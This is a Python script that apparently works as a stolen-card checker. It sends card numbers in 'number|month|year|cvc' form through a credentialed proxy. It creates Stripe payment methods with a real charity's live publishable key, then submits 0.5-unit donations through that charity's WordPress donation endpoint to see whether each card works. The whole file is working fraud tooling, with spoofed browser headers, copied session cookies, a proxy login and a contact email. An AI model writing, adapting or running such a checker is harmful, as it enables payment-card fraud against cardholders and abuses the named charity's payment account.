import requests, re
import random
from proxy import reqproxy, make_request

def Tele(ccx):
    proxy_str = "84.55.22.186:5433:Y7VIG82CR3LS:4YJKT1ICJZ4D"
    try:
        session, ip = reqproxy(proxy_str)
    except:
        session = None
    
    #print(f"IP Address: {ip}")
    ccx = ccx.strip()
    parts = ccx.split("|")
    
    if len(parts) < 4:
        return "Invalid card format"
    
    n = parts[0]
    mm = parts[1]
    yy = parts[2]
    cvc = parts[3]
    
    if "20" in yy:  # Mo3gza
        yy = yy.split("20")[1]
    
    r = requests.session()
    random_amount1 = random.randint(2, 9)
    random_amount2 = random.randint(1, 99)

    # First request to Stripe API
    headers = {
        'authority': 'api.stripe.com',
        'accept': 'application/json',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
    }
    
    data = f'type=card&billing_details[name]=Sakura&card[number]={n}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}&guid=NA&muid=NA&sid=NA&payment_user_agent=stripe.js%2F882aee1fe0%3B+stripe-js-v3%2F882aee1fe0%3B+card-element&key=pk_live_51MrJUoFYWOfRAL36tEpAYV8qK1PEbiqp3QXs3wjZTLCImyIh2mmkYi8nW2tZBVvfgZG7UVaurtWfwkigqQAD6KJg00VB6fcBoS'
    
    try:
        if session:
            response = session.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
        else:
            response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
        
        response_json = response.json()
        
        if 'id' not in response_json:
            return response_json.get('error', {}).get('message', 'Failed to create payment method')
        
        pm = response_json['id']
    except Exception as e:
        return f"Stripe API error: {str(e)}"
    
    # Second request to donation site
    cookies = {
        'cookieyes-consent': 'consentid:U2xJbm9pU0JsQXdjMlk3UW94dG5mUjlyZHoyc204dE8,consent:yes,action:yes,necessary:yes,functional:yes,analytics:yes,performance:yes,advertisement:yes',
        '__stripe_mid': '8ed37343-5b15-4847-af42-98bfd05c715b027e96',
        '__stripe_sid': 'b3b2f061-20af-428e-99d8-07de689475fbcacadf',
    }
    
    headers2 = {
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'Accept-Language': 'en-US,en;q=0.9',
        'Connection': 'keep-alive',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'Origin': 'https://christiantvireland.ie',
        'Referer': 'https://christiantvireland.ie/donate/',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin',
        'User-Agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
        'X-Requested-With': 'XMLHttpRequest',
        'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
    }
    
    data2 = {
        'action': 'wp_full_stripe_inline_donation_charge',
        'wpfs-form-name': 'website_donation',
        'wpfs-form-get-parameters': '%7B%7D',
        'wpfs-custom-amount': 'other',
        'wpfs-custom-amount-unique': '0.5',
        'wpfs-donation-frequency': 'one-time',
        'wpfs-card-holder-email': 'thazioffical@gmail.com',
        'wpfs-card-holder-name': 'Sakura',
        'wpfs-stripe-payment-method-id': f'{pm}',
    }
    
    try:
        if session:
            response2 = session.post('https://christiantvireland.ie/wp-admin/admin-ajax.php', cookies=cookies, headers=headers2, data=data2)
        else:
            response2 = requests.post('https://christiantvireland.ie/wp-admin/admin-ajax.php', cookies=cookies, headers=headers2, data=data2)
        
        response2_json = response2.json()
        
        if 'message' in response2_json:
            return response2_json['message']
        else:
            return str(response2_json)
            
    except Exception as e:
        return f"Donation site error: {str(e)}"